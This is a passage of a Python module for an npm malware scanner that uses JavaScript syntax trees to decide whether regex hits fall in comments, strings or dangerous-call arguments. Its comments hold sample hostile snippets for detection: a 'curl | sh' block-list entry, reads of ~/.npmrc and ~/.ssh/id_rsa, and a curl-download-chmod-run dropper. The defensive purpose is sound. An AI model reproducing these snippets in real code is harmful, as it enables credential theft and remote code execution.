"""Uses the JS syntax tree to decide **the nature of a match location** -- what a regex cannot see.

## Why this is needed
A regex sees the file as plain text. So these three cannot be told apart:

    // apiKey: process.env.OPENAI_API_KEY        comment
    const deny = ["curl | sh"];                  block list (string)
    fs.readFileSync(HOME + "/.npmrc")            real credential read

The lexer (`npm_lexer.py`) separated out **comments**. But strings cannot be separated -- a credential path is
a string to begin with, so ignoring strings wholesale would kill real detection.
What has to be distinguished is not "is it a string" but **"is that string used as an argument of a file read"**,
and that can only be answered with a syntax tree.

## Why tree-sitter
- **It parses broken code too.** It produces a tree even with minified, TS and JSX mixed in (only marked by `has_error`).
  Minified bundles are common, so a strict parser fails often.
- **Linear time.** In contrast to flow-sensitive taint analysis, which can tie up a single
  package for a long time.

## What this module does
It builds the syntax tree and, **given one byte offset, returns the nature of that spot**.
It is used to filter existing regex hits without rewriting the rules.
"""

from __future__ import annotations

import base64
import bisect
import re
import time
from collections import Counter, defaultdict, deque
from collections.abc import Callable
from contextvars import ContextVar
from dataclasses import dataclass
from enum import StrEnum
from functools import lru_cache, wraps
from typing import Any

from hyena_sast.npm_vocabulary import SENSITIVE_FILE_READS as _SENSITIVE_FILE_TARGETS

# Tree traversal limit. A minified bundle has millions of nodes, and without a limit the scan
# stalls.
_MAX_NODES = 200_000

# Calls such as file reads and execution, where the string passed as an argument carries meaning.
# A string used as an argument here is a **path/command**, not documentation.
_SINK_CALLS = (
    "readfile",
    "readfilesync",
    "createreadstream",
    "open",
    "opensync",
    "exec",
    "execsync",
    "execfile",
    "execfilesync",
    "spawn",
    "spawnsync",
    "require",
    "import",
    "access",
    "stat",
    "statsync",
    "existssync",
    # Directory listing and copy family: the argument path may point to a credential directory
    # or file.
    "readdir",
    "readdirsync",
    "opendir",
    "opendirsync",
    "copyfile",
    "copyfilesync",
    "cp",
    "cpsync",
)


@dataclass(frozen=True, slots=True)
class SiteKind:
    """Nature of the match position."""

    comment: bool = False
    string: bool = False
    # A string that is passed as an **argument of a dangerous call**. This is the axis that
    # separates it from documentation strings.
    sink_argument: bool = False
    # Inside a regex literal. Kept separate from `string`: the `string_needs_sink` rule has
    # kept
    # matches inside regex literals, and only rules that put a regex literal in
    # `Pattern.data_sites` read this slot.
    regex: bool = False


_UNKNOWN = SiteKind()


def _text(node) -> str:
    """Reads tree-sitter node text safely.

    The binding's type contract declares `Node.text` as `bytes | None`. It normally has a value
    when the original bytes were passed to parse. On an edited tree or one detached from its source,
    it falls back to an empty string so that the analyzer does not crash.
    """

    raw = node.text
    return raw.decode("utf-8", "replace") if raw is not None else ""


@lru_cache(maxsize=1)
def _parser():
    try:
        import tree_sitter_javascript as tsjs
        from tree_sitter import Language, Parser

        return Parser(Language(tsjs.language()))
    except (ImportError, AttributeError, OSError):
        # Without a parser we give up on the verdict. Failing in the **non-masking
        # direction** is the safe choice:
        # leaving a false positive because masking failed is better than missing malware
        # because of wrong masking.
        return None


def available() -> bool:
    return _parser() is not None


# A parse tree uses memory **tens of times the source size**. One large bundle can require several
# GB,
# and a bloated worker can die of OOM.
#
# Past the limit, parsing is given up -- handled the same as when there is no parser, so **the hit
# is kept**.
# Leaving a false positive because it could not be masked is better than the process dying and
# seeing nothing.
_MAX_PARSE_BYTES = 4 * 1024 * 1024

# For files over 4MiB we do not build the full tree. Only when a broad candidate is inside a
# string,
# we parse the surrounding 256KiB and check whether it is an argument of a dangerous call. The
# character radius is chosen so that the window stays under 1MiB even if it consists only of
# 4-byte UTF-8 characters.
_PARTIAL_PARSE_RADIUS_CHARS = 128 * 1024
_MAX_PARTIAL_PARSE_BYTES = 1024 * 1024


# The cache also holds memory in a multiple of the limit. Analysis proceeds one file at a time,
# so holding only the previous file still achieves the purpose of preventing per-rule reparsing.
@lru_cache(maxsize=2)
def _tree(source: str):
    """Parse only once per file.

    If each of the 17 rules in one file calls `classify`, it gets re-parsed that many times --
    tens of ms per parse, multiplied by the number of rules. The cache is kept small:
    analysis proceeds one file at a time, and source strings are large, so holding them long eats memory.
    """
    try:
        source_bytes = source.encode("utf-8", "surrogatepass")
    except UnicodeError:
        return None
    if len(source_bytes) > _MAX_PARSE_BYTES:
        return None
    parser = _parser()
    if parser is None:
        return None
    try:
        return parser.parse(source_bytes)
    except (ValueError, RecursionError, MemoryError, UnicodeError):
        return None


def _per_tree(maxsize: int):
    """Ties a cache keyed by source text to the **current tree** of that source.

    The `_tree` cache is small, so the same source is sometimes parsed again. If a cache whose results contain nodes (such as the flow index)
    is keyed by source text alone, results built from an old tree mix with nodes of the new tree, and lookups by node id miss.
    """

    def wrap(fn):
        cached = lru_cache(maxsize=maxsize)(lambda tree, *args: fn(*args))

        @wraps(fn)
        def inner(*args):
            return cached(_tree(args[0]), *args)

        # Exposes the cache clear under the same name that `lru_cache` provides. It adds
        # an attribute to a
        # function object, so pyright does not accept an assignment statement.
        inner.cache_clear = cached.cache_clear  # pyright: ignore[reportAttributeAccessIssue]
        return inner

    return wrap


# Regex match positions are **Python character indexes**, while tree-sitter takes **UTF-8 byte
# offsets**.
# Mixing the two as they are puts everything after the first non-ASCII character out of alignment.
# The conversion is done at the boundary.
#
# Calling `source[:offset].encode()` for each match is O(n) per call, so with many candidates in a
# large bundle it becomes a bottleneck itself.
# Scan the non-ASCII positions once and binary-search them.
_NON_ASCII = re.compile(r"[^\x00-\x7f]")


@lru_cache(maxsize=2)
def _offset_map(source: str):
    """Positions of non-ASCII characters and cumulative extra bytes. `None` if ASCII only (no conversion needed)."""
    if source.isascii():
        return None
    positions: list[int] = []
    extra: list[int] = []
    total = 0
    for match in _NON_ASCII.finditer(source):
        total += len(match.group(0).encode("utf-8")) - 1
        positions.append(match.start())
        extra.append(total)
    return positions, extra


def char_to_byte(source: str, offset: int) -> int:
    mapping = _offset_map(source)
    if mapping is None:
        return offset
    positions, extra = mapping
    count = bisect.bisect_left(positions, offset)
    return offset + (extra[count - 1] if count else 0)


def byte_to_char(source: str, offset: int) -> int:
    mapping = _offset_map(source)
    if mapping is None:
        return offset
    positions, extra = mapping
    low, high = 0, len(positions)
    while low < high:
        mid = (low + high) // 2
        if positions[mid] + extra[mid] - (len(source[positions[mid]].encode()) - 1) < offset:
            low = mid + 1
        else:
            high = mid
    return offset - (extra[low - 1] if low else 0)


def classify(source: str, offset: int) -> SiteKind:
    """Classifies whether the regex character `offset` is a comment, a string, or a dangerous call argument."""

    tree = _tree(source)
    if tree is None:
        return _UNKNOWN

    byte_offset = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    if node is None:
        return _UNKNOWN

    comment = string = regex = False
    cur = node
    depth = 0
    while cur is not None and depth < 40:
        if cur.type == "comment":
            comment = True
        elif cur.type in ("string", "template_string", "string_fragment"):
            string = True
        elif cur.type in ("regex", "regex_pattern"):
            regex = True
        cur = cur.parent
        depth += 1

    if not string:
        return SiteKind(comment=comment, string=False, regex=regex)
    aliases = _sink_aliases(source)
    if _in_sink_args(node, aliases):
        return SiteKind(comment=comment, string=True, sink_argument=True)
    # **Follow assignments one hop.** `const p = home + "/.ssh/id_rsa"; fs.readFileSync(p)`
    # is not a sink argument at the point of assignment, so without following one hop it is
    # dropped (a false negative).
    # Scope and reassignment are not considered -- when wrong it **keeps** the hit, which is
    # the safe direction.
    name = _assigned_name(node)
    reaches = name is not None and name in _sink_arg_names(source)
    return SiteKind(comment=comment, string=True, sink_argument=reaches)


def is_obfuscated_literal_executed(source: str, offset: int) -> bool:
    """Only retain an obfuscation-looking string inside executable source input."""
    tree = _tree(source)
    if tree is None:
        return False
    byte_offset = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    literal = False
    while node is not None:
        literal |= node.type in {"string", "template_string", "string_fragment"}
        if literal and node.type == "arguments" and node.parent is not None:
            arguments = node.named_children
            if (
                arguments
                and arguments[0].start_byte <= byte_offset < arguments[0].end_byte
                and _exec_sink(node.parent, frozenset(), _api_bindings(source)) is not None
            ):
                return True
        node = node.parent
    return False


def is_member_property(source: str, offset: int, name: str) -> bool:
    """Prove an exact property identifier, not a path inside a string.

    Missing/oversized/ambiguous syntax remains unproven; callers retain evidence.
    Offsets are Python character offsets, including after non-ASCII text.
    """

    tree = _tree(source)
    if tree is None:
        return False
    start = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(start, start)
    if node is None or node.type != "property_identifier" or _text(node) != name:
        return False
    parent = node.parent
    return (
        parent is not None
        and parent.type == "member_expression"
        and not parent.has_error
        and parent.child_by_field_name("property") == node
        and node.start_byte == start
    )


_LOCAL_FUNCTION_VALUE_TYPES = frozenset(
    {"function_expression", "function", "arrow_function", "generator_function"}
)


def _local_callable_binding(scope, name: str) -> bool | None:
    """Whether there is a statement directly under `scope` (function body or program) that declares `name`, and if so whether it is a function definition. None if there is none."""

    for statement in scope.named_children:
        kind = statement.type
        if kind in ("function_declaration", "generator_function_declaration"):
            declared = statement.child_by_field_name("name")
            if declared is not None and _text(declared) == name:
                return True
        elif kind in ("lexical_declaration", "variable_declaration"):
            for declarator in statement.named_children:
                if declarator.type != "variable_declarator":
                    continue
                target = declarator.child_by_field_name("name")
                if target is None or name not in _binding_names(target):
                    continue
                if target.type != "identifier":
                    return False
                value = _unwrap(declarator.child_by_field_name("value"))
                if value is None:
                    return _assigned_only_functions(scope, name)
                return value.type in _LOCAL_FUNCTION_VALUE_TYPES
        elif kind == "import_statement" and name in _binding_names(statement):
            return False
    return None


def _assigned_only_functions(scope, name: str) -> bool:
    """Whether only functions are assigned in `scope` to a `name` declared without a value: `var f; ... f = function () {...}`."""

    stack, seen, assigned = [scope], 0, False
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type in ("assignment_expression", "augmented_assignment_expression"):
            left = node.child_by_field_name("left")
            if left is not None and left.type == "identifier" and _text(left) == name:
                value = _unwrap(node.child_by_field_name("right"))
                if (
                    node.type != "assignment_expression"
                    or value is None
                    or value.type not in _LOCAL_FUNCTION_VALUE_TYPES
                ):
                    return False
                assigned = True
        stack.extend(node.children)
    return assigned and not stack


def is_local_callable_name(source: str, offset: int, name: str) -> bool:
    """Shows by syntax that the bare name `name(` at `offset` is not a child process call.

    True only in one of two cases: (1) that spot is a definition, not a call (the name of a function declaration or function expression, or a class or object
    method name). (2) It is a call, and the name is a parameter of the nearest enclosing function or a name defined as a function in the enclosing
    function body or at program top level. Anything else (imported names, `require` results, unknown globals, destructuring, parse failure)
    is false and leaves evidence.
    """

    tree = _tree(source)
    if tree is None:
        return False
    start = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(start, start)
    if node is None or node.start_byte != start or _text(node) != name:
        return False
    parent = node.parent
    if parent is None or parent.has_error:
        return False
    if node.type == "property_identifier":
        return parent.type == "method_definition" and parent.child_by_field_name("name") == node
    if node.type != "identifier":
        return False
    if parent.type in _FUNCTION_SCOPE_TYPES and parent.child_by_field_name("name") == node:
        return True
    if parent.type != "call_expression" or parent.child_by_field_name("function") != node:
        return False
    scope = parent.parent
    while scope is not None:
        if scope.type in ("statement_block", "program"):
            found = _local_callable_binding(scope, name)
            if found is not None:
                return found
        elif scope.type in _NESTED_FUNCTION_TYPES:
            params = _positional_params(scope)
            if any(_param_name(p) == name for p in params):
                return True
            if any(name in _binding_names(p) for p in params):
                return False
            own = scope.child_by_field_name("name")
            if own is not None and scope.type != "method_definition" and _text(own) == name:
                return True
        scope = scope.parent
    return False


def is_runtime_mode_guard(source: str, offset: int) -> bool:
    """Prove a direct NODE_ENV equality used only as a branch condition.

    Callers apply this only outside installation contexts. This does not mark
    either branch dead, suppress branch contents, or exempt environment values
    used as data. Failed/partial parsing and unknown modes retain evidence.
    """

    tree = _tree(source)
    if tree is None or tree.root_node.has_error:
        return False
    start = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(start, start)
    if node is None or node.type != "identifier" or _text(node) != "process":
        return False
    env = node.parent
    if (
        env is None
        or env.type != "member_expression"
        or env.child_by_field_name("object") != node
        or _text(env.child_by_field_name("property")) != "env"
    ):
        return False
    mode = env.parent
    if (
        mode is None
        or mode.type != "member_expression"
        or mode.child_by_field_name("object") != env
        or _text(mode.child_by_field_name("property")) != "NODE_ENV"
    ):
        return False
    comparison = mode.parent
    if comparison is None or comparison.type != "binary_expression":
        return False
    operator = comparison.child_by_field_name("operator")
    if operator is None or _text(operator) not in {"===", "!==", "==", "!="}:
        return False
    left = comparison.child_by_field_name("left")
    right = comparison.child_by_field_name("right")
    literal = right if left == mode else left if right == mode else None
    if (
        literal is None
        or literal.type != "string"
        or _text(literal)
        not in {
            f"{quote}{value}{quote}"
            for quote in ("'", '"')
            for value in ("production", "development", "test", "staging")
        }
    ):
        return False
    parent = comparison.parent
    condition = comparison
    for _ in range(8):
        if parent is None:
            return False
        if parent.type == "parenthesized_expression":
            condition, parent = parent, parent.parent
            continue
        return (
            parent.type in {"if_statement", "ternary_expression"}
            and parent.child_by_field_name("condition") == condition
        )
    return False


def classify_candidate(source: str, offset: int, *, allow_partial: bool = False) -> SiteKind:
    """Classifies a candidate position with the full AST or a bounded partial AST.

    Up to 4 MiB it is exactly the same as the existing ``classify``. For large files it cuts
    out and parses only around the candidate. If the context cannot be restored because of the
    fragment boundary, the result is UNKNOWN (all fields false) and the caller keeps the broad
    hit. So partial parsing can reduce false positives but does not silently remove existing
    hits.
    """

    if len(source) <= _MAX_PARSE_BYTES:
        try:
            source_bytes = source.encode("utf-8", "surrogatepass")
        except UnicodeError:
            return _UNKNOWN
        if len(source_bytes) <= _MAX_PARSE_BYTES:
            return classify(source, offset)
    if not allow_partial:
        return _UNKNOWN

    lo = max(0, offset - _PARTIAL_PARSE_RADIUS_CHARS)
    hi = min(len(source), offset + _PARTIAL_PARSE_RADIUS_CHARS)
    # If the start and end of the line holding the candidate can be found inside the window,
    # align to that
    # boundary. This reduces cases where an ERROR caused by cutting off unrelated trailing
    # code makes a
    # complete documentation string fail open. A one-line piece of code whose call starts
    # outside the
    # window either has no boundary or leaves a closing bracket and becomes an ERROR, so the
    # safeguard
    # below applies as is.
    line_start = source.rfind("\n", lo, offset)
    if line_start >= 0:
        lo = line_start + 1
    line_end = source.find("\n", offset, hi)
    if line_end >= 0:
        hi = line_end + 1
    fragment = source[lo:hi]
    # If it exceeds 1MiB because of abnormal surrogate combinations or similar, shrink both
    # sides by the same ratio.
    while len(fragment.encode("utf-8", "surrogatepass")) > _MAX_PARTIAL_PARSE_BYTES:
        margin = max((hi - lo) // 8, 1)
        lo = min(offset, lo + margin)
        hi = max(offset + 1, hi - margin)
        fragment = source[lo:hi]
    kind = classify(fragment, offset - lo)
    if (kind.regex or (kind.string and not kind.sink_argument)) and (lo > 0 or hi < len(source)):
        tree = _tree(fragment)
        # If the arguments of a truncated call look like a standalone string, that becomes
        # a false negative. If the
        # fragment has even one syntax error, we do not claim the context is complete and
        # fail open.
        # In a truncated fragment a division `/` can also be read as a regex literal, so
        # check for that too.
        if tree is None or tree.root_node.has_error:
            return _UNKNOWN
    return kind


@lru_cache(maxsize=4)
def _sink_arg_names(source: str) -> frozenset[str]:
    """Names that appear **as identifiers** in the argument position of a dangerous call.

    The `p` in `fs.readFileSync(p)`. A string assigned to a name in this set **ends up in a
    sink** even if it was not a sink argument at the time of assignment.
    It is built once per file and cached: `classify` is called per rule, so walking the tree on
    every call would be dozens of full traversals per file.
    """
    tree = _tree(source)
    if tree is None:
        return frozenset()
    aliases = _sink_aliases(source)
    names: set[str] = set()
    stack = [tree.root_node]
    seen = 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type == "call_expression" and _is_sink_call(node, aliases):
            args = node.child_by_field_name("arguments")
            if args is not None:
                inner = [args]
                while inner:
                    a = inner.pop()
                    if a.type == "identifier":
                        name = _text(a)
                        if name:
                            names.add(name)
                    inner.extend(a.children)
        stack.extend(node.children)
    return frozenset(names)


# A form that wraps a sink and uses it under another name. By name alone it is not in the list, so
# string verification
# **throws away a real detection.** Example:
#
# const execAsync = promisify(exec);
# await execAsync(
# "curl https://.../javaagent -o javaagent && chmod +x javaagent && ./javaagent"
# );
#
# It is a dropper, but `execasync` was not in `_SINK_CALLS`, so the argument string was
# classified as "not a sink argument". The alias is followed one hop.
_SINK_WRAPPERS = ("promisify", "callbackify")


def _is_sink_name(name: str, aliases: frozenset[str] = frozenset()) -> bool:
    lowered = name.lower()
    tail = lowered.rsplit(".", 1)[-1]
    return tail in _SINK_CALLS or lowered in _SINK_CALLS or tail in aliases or lowered in aliases


@lru_cache(maxsize=4)
def _sink_aliases(source: str) -> frozenset[str]:
    """**Other names** that point to a sink. Returned in lowercase.

    It looks at three forms. It does not look at scope or reassignment. When wrong, it errs
    toward recognizing **more** sinks, which for string verification means keeping the hit
    (= not missing it).

        const run = exec;                      direct alias
        const execAsync = promisify(exec);     wrapping call
        const { exec: run } = require("node:child_process");   destructuring rename
    """

    tree = _tree(source)
    if tree is None:
        return frozenset()
    aliases: set[str] = set()
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type == "variable_declarator":
            name_node = node.child_by_field_name("name")
            value = node.child_by_field_name("value")
            if name_node is not None and value is not None:
                target = _text(name_node)
                if name_node.type == "identifier" and target:
                    # const run = exec;  /  const run = cp.exec;
                    if value.type in ("identifier", "member_expression") and _is_sink_name(
                        _text(value)
                    ):
                        aliases.add(target.lower())
                    # const execAsync = promisify(exec);
                    elif value.type == "call_expression":
                        fn = value.child_by_field_name("function")
                        args = value.child_by_field_name("arguments")
                        if (
                            fn is not None
                            and args is not None
                            and _text(fn).lower().rsplit(".", 1)[-1] in _SINK_WRAPPERS
                            and any(
                                _is_sink_name(_text(child))
                                for child in args.children
                                if child.type in ("identifier", "member_expression")
                            )
                        ):
                            aliases.add(target.lower())
                elif name_node.type == "object_pattern":
                    # const { exec: run } = require("node:child_process");
                    for child in name_node.children:
                        if child.type != "pair_pattern":
                            continue
                        key = child.child_by_field_name("key")
                        renamed = child.child_by_field_name("value")
                        if (
                            key is not None
                            and renamed is not None
                            and _is_sink_name(_text(key))
                            and _text(renamed)
                        ):
                            aliases.add(_text(renamed).lower())
        stack.extend(node.children)
    return frozenset(aliases)


def _is_sink_call(call, aliases: frozenset[str] = frozenset()) -> bool:
    fn = call.child_by_field_name("function")
    if fn is None:
        return False
    # For a member access such as `fs.readFileSync`, only the last segment is looked at.
    return _is_sink_name(_text(fn), aliases)


def _assigned_name(node) -> str | None:
    """If this node is a value assigned to a variable, the name of that variable."""
    cur, depth = node, 0
    while cur is not None and depth < 40:
        parent = cur.parent
        if parent is not None:
            # Warning: do not compare with `is` -- py-tree-sitter creates a **new Node
            # object** on every field
            # access, so an identity comparison is always false. `==` compares the
            # node id.
            if parent.type == "variable_declarator" and cur == parent.child_by_field_name("value"):
                name = parent.child_by_field_name("name")
                if name is not None and name.type == "identifier":
                    return _text(name)
            if parent.type == "assignment_expression" and cur == parent.child_by_field_name(
                "right"
            ):
                left = parent.child_by_field_name("left")
                if left is not None and left.type == "identifier":
                    return _text(left)
        cur = parent
        depth += 1
    return None


def _in_sink_args(node, aliases: frozenset[str] = frozenset()) -> bool:
    """Whether this node is inside the **argument list** of a dangerous call."""
    cur, depth = node, 0
    while cur is not None and depth < 40:
        parent = cur.parent
        if parent is not None and parent.type == "call_expression" and cur.type == "arguments":
            fn = parent.child_by_field_name("function")
            # For a member access such as `fs.readFileSync`, only the last segment is
            # looked at.
            if fn is not None and _is_sink_name(_text(fn), aliases):
                return True
        cur = parent
        depth += 1
    return False


# Calls that run a command string through a shell. The `exec` family always uses a shell, and the
# `spawn` family
# treats the string as a command only when the `shell` option is on or the first argument is a
# shell.
_SHELL_RUN_CALLS = frozenset({"exec", "execsync"})
_SHELL_OPTION_CALLS = frozenset(
    {"spawn", "spawnsync", "execfile", "execfilesync", "execa", "execasync"}
)
_SHELL_PROGRAMS = frozenset(
    {"sh", "bash", "zsh", "dash", "ksh", "ash", "cmd", "cmd.exe", "powershell", "pwsh"}
)
# Iteration methods that pass the value through unchanged: the first callback parameter is the
# element.
_ELEMENT_CALLBACK_METHODS = frozenset(
    {"foreach", "map", "flatmap", "filter", "find", "findlast", "some", "every"}
)
# Methods that return (part of) the receiver's value as the result.
_CARRYING_METHODS = frozenset(
    {
        "map",
        "flatmap",
        "filter",
        "find",
        "findlast",
        "slice",
        "concat",
        "join",
        "reverse",
        "sort",
        "flat",
        "at",
        "trim",
        "trimstart",
        "trimend",
        "replace",
        "replaceall",
        "tostring",
        "valueof",
        "padstart",
        "padend",
    }
)
# Methods that put the argument value into the receiver array.
_COLLECTING_METHODS = frozenset({"push", "unshift"})
_SHELL_FLOW_DEPTH = 8


def _shell_run_call(call, carrier, aliases: frozenset[str]) -> bool:
    """Whether this call that takes `carrier` as an argument runs a command through a shell."""

    fn = call.child_by_field_name("function")
    args = call.child_by_field_name("arguments")
    if fn is None or args is None:
        return False
    name = _text(fn).lower()
    tail = name.rsplit(".", 1)[-1]
    if tail in _SHELL_RUN_CALLS or tail in aliases or name in aliases:
        return True
    if tail not in _SHELL_OPTION_CALLS:
        return False
    positional = [a for a in args.named_children if a.type != "comment"]
    for arg in positional:
        if arg.type != "object":
            continue
        for pair in arg.named_children:
            if pair.type != "pair":
                continue
            key = pair.child_by_field_name("key")
            value = pair.child_by_field_name("value")
            if (
                key is not None
                and _text(key).strip("'\"") == "shell"
                and value is not None
                and value.type not in ("false", "null", "undefined")
            ):
                return True
    if positional and positional[0].type == "string" and positional[0] != carrier:
        program = _text(positional[0]).strip("'\"`").rsplit("/", 1)[-1].lower()
        return program in _SHELL_PROGRAMS
    return False


def _local_functions(root) -> dict[str, Any]:
    """Functions in the same file that can be called by name. If several share a name, the first."""

    out: dict[str, Any] = {}
    stack, seen = [root], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type in _NESTED_FUNCTION_TYPES:
            name = _function_name(node)
            if name and name not in out:
                out[name] = node
        stack.extend(node.children)
    return out


class _ShellFlow:
    """Follows by name whether a string value goes to the argument of a shell-exec call in the same file.

    Scopes and reassignment are not considered: the same name counts as the same value. When wrong, it errs on the side of **keeping** the grade.
    """

    def __init__(self, source: str, root) -> None:
        self.root = root
        self.aliases = _sink_aliases(source)
        self.functions = _local_functions(root)
        self.seen: set[tuple[str, int]] = set()
        self.budget = _MAX_NODES

    def name_reaches(self, name: str, scope, depth: int) -> bool:
        key = (name, scope.start_byte)
        if depth > _SHELL_FLOW_DEPTH or key in self.seen:
            return False
        self.seen.add(key)
        stack = [scope]
        while stack and self.budget > 0:
            node = stack.pop()
            self.budget -= 1
            if node.type == "identifier" and _text(node) == name and not self._defines(node):
                if self.value_reaches(node, depth):
                    return True
            stack.extend(node.children)
        return False

    @staticmethod
    def _defines(node) -> bool:
        parent = node.parent
        if parent is None:
            return False
        if parent.type == "variable_declarator" and node == parent.child_by_field_name("name"):
            return True
        if parent.type in ("formal_parameters", "function_declaration"):
            return True
        return parent.type == "assignment_pattern" and node == parent.child_by_field_name("left")

    def _callback_param(self, callback, depth: int) -> bool:
        callback = _unwrap(callback)
        if callback is None:
            return False
        if callback.type == "identifier":
            callback = self.functions.get(_text(callback))
            if callback is None:
                return False
        if callback.type not in _NESTED_FUNCTION_TYPES:
            return False
        params = [p for p in _positional_params(callback) if p.type != "comment"]
        name = _param_name(params[0]) if params else None
        body = callback.child_by_field_name("body")
        return bool(name and body is not None and self.name_reaches(name, body, depth + 1))

    def _function_param(self, function, index: int, depth: int) -> bool:
        params = [p for p in _positional_params(function) if p.type != "comment"]
        if index >= len(params):
            return False
        name = _param_name(params[index])
        body = function.child_by_field_name("body")
        return bool(name and body is not None and self.name_reaches(name, body, depth + 1))

    def _calls_of(self, name: str, depth: int) -> bool:
        stack = [self.root]
        while stack and self.budget > 0:
            node = stack.pop()
            self.budget -= 1
            if node.type == "call_expression":
                fn = node.child_by_field_name("function")
                if fn is not None and fn.type == "identifier" and _text(fn) == name:
                    if self.value_reaches(node, depth + 1):
                        return True
            stack.extend(node.children)
        return False

    def value_reaches(self, node, depth: int) -> bool:
        """Does the value of `node` (or a value that contains it) go to an argument of a shell execution call?"""

        if depth > _SHELL_FLOW_DEPTH:
            return False
        cur = node
        for _ in range(60):
            parent = cur.parent
            if parent is None:
                return False
            kind = parent.type
            if kind in (
                "template_substitution",
                "template_string",
                "string",
                "binary_expression",
                "array",
                "parenthesized_expression",
                "ternary_expression",
                "spread_element",
                "object",
                "await_expression",
                "sequence_expression",
                "as_expression",
                "non_null_expression",
            ):
                cur = parent
                continue
            if kind == "pair":
                if cur != parent.child_by_field_name("value"):
                    return False
                cur = parent
                continue
            if kind == "subscript_expression":
                if cur != parent.child_by_field_name("object"):
                    return False
                cur = parent
                continue
            if kind == "member_expression":
                if cur != parent.child_by_field_name("object"):
                    return False
                call = parent.parent
                if (
                    call is not None
                    and call.type == "call_expression"
                    and (parent == call.child_by_field_name("function"))
                ):
                    prop = parent.child_by_field_name("property")
                    method = _text(prop).lower() if prop is not None else ""
                    args = call.child_by_field_name("arguments")
                    if method in _ELEMENT_CALLBACK_METHODS and args is not None:
                        positional = [a for a in args.named_children if a.type != "comment"]
                        if positional and self._callback_param(positional[0], depth):
                            return True
                    if method in _CARRYING_METHODS:
                        cur = call
                        continue
                    return False
                cur = parent  # property read: takes out part of a value
                continue
            if kind == "arguments":
                call = parent.parent
                if call is None or call.type != "call_expression":
                    return False
                if _shell_run_call(call, cur, self.aliases):
                    return True
                fn = _unwrap(call.child_by_field_name("function"))
                if fn is None:
                    return False
                if fn.type == "identifier":
                    function = self.functions.get(_text(fn))
                    if function is None:
                        return False
                    positional = [a for a in parent.named_children if a.type != "comment"]
                    return cur in positional and self._function_param(
                        function, positional.index(cur), depth
                    )
                if fn.type == "member_expression":
                    prop = fn.child_by_field_name("property")
                    obj = _unwrap(fn.child_by_field_name("object"))
                    method = _text(prop).lower() if prop is not None else ""
                    if (
                        method in _COLLECTING_METHODS
                        and obj is not None
                        and obj.type == "identifier"
                    ):
                        return self.name_reaches(_text(obj), self.root, depth + 1)
                    if method == "concat":
                        cur = call
                        continue
                return False
            if kind == "variable_declarator":
                if cur != parent.child_by_field_name("value"):
                    return False
                target = parent.child_by_field_name("name")
                if target is None or target.type != "identifier":
                    return False
                return self.name_reaches(_text(target), self.root, depth + 1)
            if kind == "assignment_expression":
                if cur != parent.child_by_field_name("right"):
                    return False
                target = parent.child_by_field_name("left")
                if target is None or target.type != "identifier":
                    return False
                return self.name_reaches(_text(target), self.root, depth + 1)
            if kind == "for_in_statement":
                if cur != parent.child_by_field_name("right"):
                    return False
                left = parent.child_by_field_name("left")
                body = parent.child_by_field_name("body")
                names = _binding_names(left) if left is not None else set()
                return body is not None and any(
                    self.name_reaches(n, body, depth + 1) for n in names
                )
            if kind == "return_statement" or (
                kind == "arrow_function" and cur == parent.child_by_field_name("body")
            ):
                function = parent if kind == "arrow_function" else parent.parent
                while function is not None and function.type not in _NESTED_FUNCTION_TYPES:
                    function = function.parent
                name = _function_name(function) if function is not None else None
                return bool(name and self._calls_of(name, depth))
            return False
        return False


def string_value_reaches_shell(source: str, offset: int) -> bool:
    """Whether the string value at character `offset` goes, in the same file, to a shell-exec call (`exec` family, or `spawn` family with a shell enabled).

    Follows array element -> iteration (`forEach`, `map`, `for...of`, index), same-file function argument, embedding in another template,
    and assignment by name (depth limit `_SHELL_FLOW_DEPTH`). False if there is no syntax tree (over 4 MiB or no parser).
    Used only for lowering string data in `reverse-shell`.
    """

    tree = _tree(source)
    if tree is None:
        return False
    byte_offset = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    if node is None:
        return False
    try:
        return _ShellFlow(source, tree.root_node).value_reaches(node, 0)
    except RecursionError:
        return True


@dataclass(frozen=True, slots=True)
class DataSiteSyntax:
    """Facts that the data-slot decision (`npm_patterns.site_class`) reads from the syntax tree.

    If `known` is False, the tree could not be built (no parser, over 4 MiB) or the slot was not found.
    """

    known: bool = False
    string: bool = False
    regex: bool = False
    # Arguments of exec or file calls (including one-hop assignment):
    # `SiteKind.sink_argument`.
    sink_argument: bool = False
    # Arguments of network calls (`fetch`, `request`, `get`, `post`, `connect`, `send`, etc.)
    # in the same function.
    request_argument: bool = False
    # Elements of an array with three or more strings, or of `new Set([...])`.
    list_element: bool = False
    # Key names of an object literal (`{ GITHUB_TOKEN: mask }`). String keys belong to
    # `string`.
    object_key: bool = False


# A call that sends a value. Strings in this argument are the request destination or body.
_REQUEST_CALLS = frozenset(
    {
        "fetch",
        "request",
        "get",
        "post",
        "put",
        "patch",
        "axios",
        "got",
        "connect",
        "createconnection",
        "send",
        "sendbeacon",
        "websocket",
        "eventsource",
    }
)
_STRING_NODE_TYPES = frozenset({"string", "template_string"})


def _request_argument(node) -> bool:
    cur, depth = node, 0
    while cur is not None and depth < 40:
        if cur.type in _FUNCTION_SCOPE_TYPES:
            return False
        parent = cur.parent
        if (
            parent is not None
            and cur.type == "arguments"
            and parent.type in ("call_expression", "new_expression")
        ):
            fn = parent.child_by_field_name("function") or parent.child_by_field_name("constructor")
            if fn is not None and _text(fn).lower().rsplit(".", 1)[-1] in _REQUEST_CALLS:
                return True
        cur = parent
        depth += 1
    return False


def _list_element(node) -> bool:
    cur, depth = node, 0
    while cur is not None and cur.type not in _STRING_NODE_TYPES and depth < 8:
        cur = cur.parent
        depth += 1
    if cur is None or cur.type not in _STRING_NODE_TYPES:
        return False
    array = cur.parent
    if array is None or array.type != "array":
        return False
    if sum(child.type in _STRING_NODE_TYPES for child in array.named_children) >= 3:
        return True
    arguments = array.parent
    owner = arguments.parent if arguments is not None else None
    return (
